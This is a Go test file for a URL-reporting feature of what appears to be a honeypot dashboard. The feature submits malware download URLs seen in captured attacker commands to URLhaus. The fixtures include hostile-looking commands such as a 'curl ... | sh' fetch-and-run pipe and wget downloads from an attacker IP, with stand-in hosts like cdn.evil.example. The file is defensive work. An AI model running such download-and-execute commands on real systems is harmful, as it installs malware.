package main

import (
	"io"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
)

func TestShareableURLs(t *testing.T) {
	for _, u := range []string{"http://94.102.61.22/b/amd64", "https://cdn.evil.example/x.sh", "http://1.2.3.4:81/i"} {
		if !shareable(u) {
			t.Fatalf("%s should be shareable", u)
		}
	}
	for _, u := range []string{"ftp://x/y", "http://x/", "not a url", "http://"} {
		if shareable(u) {
			t.Fatalf("%s should not be shareable", u)
		}
	}
}

// fakeURLhaus records every submission and answers ok.
func fakeURLhaus(t *testing.T) (*[]string, *[]string) {
	var bodies, keys []string
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		b, _ := io.ReadAll(r.Body)
		bodies = append(bodies, string(b))
		keys = append(keys, r.Header.Get("Auth-Key"))
		io.WriteString(w, `{"query_status":"ok"}`)
	}))
	t.Cleanup(srv.Close)
	t.Setenv("URLHAUS_URL", srv.URL+"/")
	return &bodies, &keys
}

// Seeing a download URL must never send anything by itself: only a click does.
func TestURLhausNeverAutomatic(t *testing.T) {
	bodies, _ := fakeURLhaus(t)
	b := testBrain(t)
	b.mu.Lock()
	b.bestCommand("9.9.9.9", "wget -t 1 http://94.102.61.22/b/amd64", false)
	b.mu.Unlock()
	if len(*bodies) != 0 {
		t.Fatalf("submitted without a click: %v", *bodies)
	}
}

func TestURLhausReportOnClick(t *testing.T) {
	bodies, keys := fakeURLhaus(t)
	b := testBrain(t)
	b.cfg.URLhausKey = "k3y"
	b.mu.Lock()
	b.bestCommand("9.9.9.9", "wget -t 1 http://94.102.61.22/b/amd64; curl -s http://94.102.61.22/x.sh | sh", false)
	b.mu.Unlock()

	sent, err := b.reportURLhaus("9.9.9.9")
	if err != nil || len(sent) != 2 || len(*bodies) != 2 {
		t.Fatalf("sent %v, err %v, posts %d", sent, err, len(*bodies))
	}
	if !strings.Contains((*bodies)[0], "threat=malware_download") || (*keys)[0] != "k3y" {
		t.Fatalf("bad submission %q key %q", (*bodies)[0], (*keys)[0])
	}
	if strings.Contains((*bodies)[0], "anon=1") {
		t.Fatal("with an Auth-Key the submission is not anonymous")
	}
	// a second click sends nothing new
	if sent, err := b.reportURLhaus("9.9.9.9"); err == nil || len(sent) != 0 || len(*bodies) != 2 {
		t.Fatalf("second click resent: %v %v", sent, err)
	}
	b.mu.Lock()
	defer b.mu.Unlock()
	found := false
	for _, e := range b.S.Feed {
		if e.Kind == "report" && strings.Contains(e.Msg, "URLhaus") {
			found = true
		}
	}
	if !found {
		t.Fatal("a URLhaus submission should leave a report-kind event")
	}
}

func TestURLhausWithoutKeyIsAnonymous(t *testing.T) {
	bodies, keys := fakeURLhaus(t)
	b := testBrain(t)
	b.mu.Lock()
	b.bestCommand("9.9.9.9", "wget http://94.102.61.22/b/amd64", false)
	b.mu.Unlock()
	if _, err := b.reportURLhaus("9.9.9.9"); err != nil {
		t.Fatal(err)
	}
	if !strings.Contains((*bodies)[0], "anon=1") || (*keys)[0] != "" {
		t.Fatalf("without a key: %q %q", (*bodies)[0], (*keys)[0])
	}
}

func TestURLhausDailyCap(t *testing.T) {
	bodies, _ := fakeURLhaus(t)
	b := testBrain(t)
	b.cfg.URLhausDaily = 1
	b.mu.Lock()
	b.bestCommand("9.9.9.9", "wget http://94.102.61.22/a; wget http://94.102.61.22/b", false)
	b.mu.Unlock()
	sent, _ := b.reportURLhaus("9.9.9.9")
	if len(sent) != 1 || len(*bodies) != 1 {
		t.Fatalf("cap 1 a day: sent %v", sent)
	}
}

func TestURLhausRouteNeedsPostAndHeader(t *testing.T) {
	b := testBrain(t)
	b.cfg.DashPass = "pw"
	h := b.routes()
	r := httptest.NewRequest("GET", "/api/urlhaus", nil)
	r.SetBasicAuth("admin", "pw")
	w := httptest.NewRecorder()
	h.ServeHTTP(w, r)
	if w.Code != http.StatusMethodNotAllowed {
		t.Fatalf("GET: %d", w.Code)
	}
}
